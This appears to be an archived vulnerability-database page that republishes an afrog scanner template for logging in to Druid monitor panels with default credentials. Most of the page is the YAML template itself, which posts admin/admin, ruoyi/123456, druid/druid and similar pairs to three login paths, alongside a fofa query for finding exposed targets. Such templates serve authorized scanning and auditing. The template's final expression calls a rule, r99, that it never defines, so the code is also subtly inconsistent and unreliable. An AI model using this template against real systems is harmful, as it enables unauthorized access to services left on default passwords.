---
title: 'druid-default-login: Apache Druid Default Login'
cve: ''
severity: 高危
type: ''
vendor: apache
product: Apache Druid
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/druid-default-login.yaml
biupoc_url: https://poc.biu.life/ti/YDKLElohWziA5a-ZkvdcMAjmljLyhoSzwnunJMd9d1CFrknLahG_So3ctCxOIitHFH5rQN6O2Eavyf9dOP8
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/druid/druid-default-login.yaml
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/druid-default-login-2.yaml
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/druid-default-password-1.yaml
- https://druid.apache.org/docs/latest/development/extensions-core/druid-basic-security/
- https://druid.apache.org/docs/latest/operations/security-user-auth/
- https://stackoverflow.com/questions/71439209/how-to-change-the-druid-admin-default-password
- https://github.com/TideSec/TscanPlus/issues/1368
- https://druid.apache.org/docs/latest/operations/auth/
- https://docs.aws.amazon.com/solutions/latest/scalable-analytics-using-apache-druid-on-aws/default-users.html
---

# druid-default-login: Apache Druid Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/YDKLElohWziA5a-ZkvdcMAjmljLyhoSzwnunJMd9d1CFrknLahG_So3ctCxOIitHFH5rQN6O2Eavyf9dOP8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Apache Druid
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Apache Druid default login information (admin/admin) was discovered.fofa: title="druid monitor"

## PoC

```yaml
id: druid-default-login

info:
  name: Apache Druid Default Login
  author: pikpikcu
  severity: high
  verified: false
  description: |-
    Apache Druid default login information (admin/admin) was discovered.
    fofa: title="druid monitor"
  tags: druid,default-login
  created: 2023/06/23

set:
  username: "admin"
  password: "admin"
  username-1: "ruoyi"
  password-1: "123456"
  username-2: "druid"
  password-2: "druid"
  password-3: "admin123"
  password-4: "admin888"

rules:
  r0:
    request:
      method: POST
      path: /druid/submitLogin
      body: loginUsername={{username}}&loginPassword={{password}}
    expression: 'response.status == 200 && "^success$".bmatches(response.body)'
  r1:
    request:
      method: POST
      path: /druid/submitLogin
      body: loginUsername={{username}}&loginPassword={{password-1}}
    expression: 'response.status == 200 && "^success$".bmatches(response.body)'
  r2:
    request:
      method: POST
      path: /druid/submitLogin
      body: loginUsername={{username}}&loginPassword={{password-2}}
    expression: 'response.status == 200 && "^success$".bmatches(response.body)'
  r3:
    request:
      method: POST
      path: /druid/submitLogin
      body: loginUsername={{username}}&loginPassword={{password-3}}
    expression: 'response.status == 200 && "^success$".bmatches(response.body)'
  r4:
    request:
      method: POST
      path: /druid/submitLogin
      body: loginUsername={{username}}&loginPassword={{password-4}}
    expression: 'response.status == 200 && "^success$".bmatches(response.body)'
  r5:
    request:
      method: POST
      path: /druid/submitLogin
      body: loginUsername={{username-1}}&loginPassword={{password-1}}
    expression: 'response.status == 200 && "^success$".bmatches(response.body)'
  r6:
    request:
      method: POST
      path: /druid/submitLogin
      body: loginUsername={{username-1}}&loginPassword={{password-3}}
    expression: 'response.status == 200 && "^success$".bmatches(response.body)'
  r7:
    request:
      method: POST
      path: /druid/submitLogin
      body: loginUsername={{username-1}}&loginPassword={{password-4}}
    expression: 'response.status == 200 && "^success$".bmatches(response.body)'
  r8:
    request:
      method: POST
      path: /druid/submitLogin
      body: loginUsername={{username-2}}&loginPassword={{password-2}}
    expression: 'response.status == 200 && "^success$".bmatches(response.body)'
  r9:
    request:
      method: POST
      path: /druid/submitLogin
      body: loginUsername={{username-2}}&loginPassword={{password-3}}
    expression: 'response.status == 200 && "^success$".bmatches(response.body)'
  r10:
    request:
      method: POST
      path: /druid/submitLogin
      body: loginUsername={{username-2}}&loginPassword={{password-4}}
    expression: 'response.status == 200 && "^success$".bmatches(response.body)'
  r00:
    request:
      method: POST
      path: /submitLogin
      body: loginUsername={{username}}&loginPassword={{password}}
    expression: 'response.status == 200 && "^success$".bmatches(response.body)'
  r11:
    request:
      method: POST
      path: /submitLogin
      body: loginUsername={{username}}&loginPassword={{password-1}}
    expression: 'response.status == 200 && "^success$".bmatches(response.body)'
  r22:
    request:
      method: POST
      path: /submitLogin
      body: loginUsername={{username}}&loginPassword={{password-2}}
    expression: 'response.status == 200 && "^success$".bmatches(response.body)'
  r33:
    request:
      method: POST
      path: /submitLogin
      body: loginUsername={{username}}&loginPassword={{password-3}}
    expression: 'response.status == 200 && "^success$".bmatches(response.body)'
  r44:
    request:
      method: POST
      path: /submitLogin
      body: loginUsername={{username}}&loginPassword={{password-4}}
    expression: 'response.status == 200 && "^success$".bmatches(response.body)'
  r55:
    request:
      method: POST
      path: /submitLogin
      body: loginUsername={{username-1}}&loginPassword={{password-1}}
    expression: 'response.status == 200 && "^success$".bmatches(response.body)'
  r66:
    request:
      method: POST
      path: /submitLogin
      body: loginUsername={{username-1}}&loginPassword={{password-3}}
    expression: 'response.status == 200 && "^success$".bmatches(response.body)'
  r77:
    request:
      method: POST
      path: /submitLogin
      body: loginUsername={{username-1}}&loginPassword={{password-4}}
    expression: 'response.status == 200 && "^success$".bmatches(response.body)'
  r88:
    request:
      method: POST
      path: /submitLogin
      body: loginUsername={{username-2}}&loginPassword={{password-2}}
    expression: 'response.status == 200 && "^success$".bmatches(response.body)'
  r90:
    request:
      method: POST
      path: /submitLogin
      body: loginUsername={{username-2}}&loginPassword={{password-3}}
    expression: 'response.status == 200 && "^success$".bmatches(response.body)'
  r100:
    request:
      method: POST
      path: /submitLogin
      body: loginUsername={{username-2}}&loginPassword={{password-4}}
    expression: 'response.status == 200 && "^success$".bmatches(response.body)'
  r000:
    request:
      method: POST
      path: /prod-api/druid/submitLogin
      body: loginUsername={{username}}&loginPassword={{password}}
    expression: 'response.status == 200 && "^success$".bmatches(response.body)'
  r111:
    request:
      method: POST
      path: /prod-api/druid/submitLogin
      body: loginUsername={{username}}&loginPassword={{password-1}}
    expression: 'response.status == 200 && "^success$".bmatches(response.body)'
  r222:
    request:
      method: POST
      path: /prod-api/druid/submitLogin
      body: loginUsername={{username}}&loginPassword={{password-2}}
    expression: 'response.status == 200 && "^success$".bmatches(response.body)'
  r333:
    request:
      method: POST
      path: /prod-api/druid/submitLogin
      body: loginUsername={{username}}&loginPassword={{password-3}}
    expression: 'response.status == 200 && "^success$".bmatches(response.body)'
  r444:
    request:
      method: POST
      path: /prod-api/druid/submitLogin
      body: loginUsername={{username}}&loginPassword={{password-4}}
    expression: 'response.status == 200 && "^success$".bmatches(response.body)'
  r555:
    request:
      method: POST
      path: /prod-api/druid/submitLogin
      body: loginUsername={{username-1}}&loginPassword={{password-1}}
    expression: 'response.status == 200 && "^success$".bmatches(response.body)'
  r666:
    request:
      method: POST
      path: /prod-api/druid/submitLogin
      body: loginUsername={{username-1}}&loginPassword={{password-3}}
    expression: 'response.status == 200 && "^success$".bmatches(response.body)'
  r777:
    request:
      method: POST
      path: /prod-api/druid/submitLogin
      body: loginUsername={{username-1}}&loginPassword={{password-4}}
    expression: 'response.status == 200 && "^success$".bmatches(response.body)'
  r888:
    request:
      method: POST
      path: /prod-api/druid/submitLogin
      body: loginUsername={{username-2}}&loginPassword={{password-2}}
    expression: 'response.status == 200 && "^success$".bmatches(response.body)'
  r999:
    request:
      method: POST
      path: /prod-api/druid/submitLogin
      body: loginUsername={{username-2}}&loginPassword={{password-3}}
    expression: 'response.status == 200 && "^success$".bmatches(response.body)'
  r1000:
    request:
      method: POST
      path: /prod-api/druid/submitLogin
      body: loginUsername={{username-2}}&loginPassword={{password-4}}
    expression: 'response.status == 200 && "^success$".bmatches(response.body)'
expression: r0() || r1() || r2() || r3() || r4() || r5() || r6() || r7() || r8() || r9() || r10() || r00() || r11() || r22() || r33() || r44() || r55() || r66() || r77() || r88() || r99() || r100() || r000() || r111() || r222() || r333() || r444() || r555() || r666() || r777() || r888() || r999() || r1000()
```

独立文件：[`pocs/2025/2025_druid-default-login-apache-druid-default-login.yaml`](../../pocs/2025/2025_druid-default-login-apache-druid-default-login.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/druid-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/druid/druid-default-login.yaml
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/druid-default-login-2.yaml
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/druid-default-password-1.yaml
- https://druid.apache.org/docs/latest/development/extensions-core/druid-basic-security/
- https://druid.apache.org/docs/latest/operations/security-user-auth/
- https://stackoverflow.com/questions/71439209/how-to-change-the-druid-admin-default-password
- https://github.com/TideSec/TscanPlus/issues/1368
- https://druid.apache.org/docs/latest/operations/auth/
- https://docs.aws.amazon.com/solutions/latest/scalable-analytics-using-apache-druid-on-aws/default-users.html
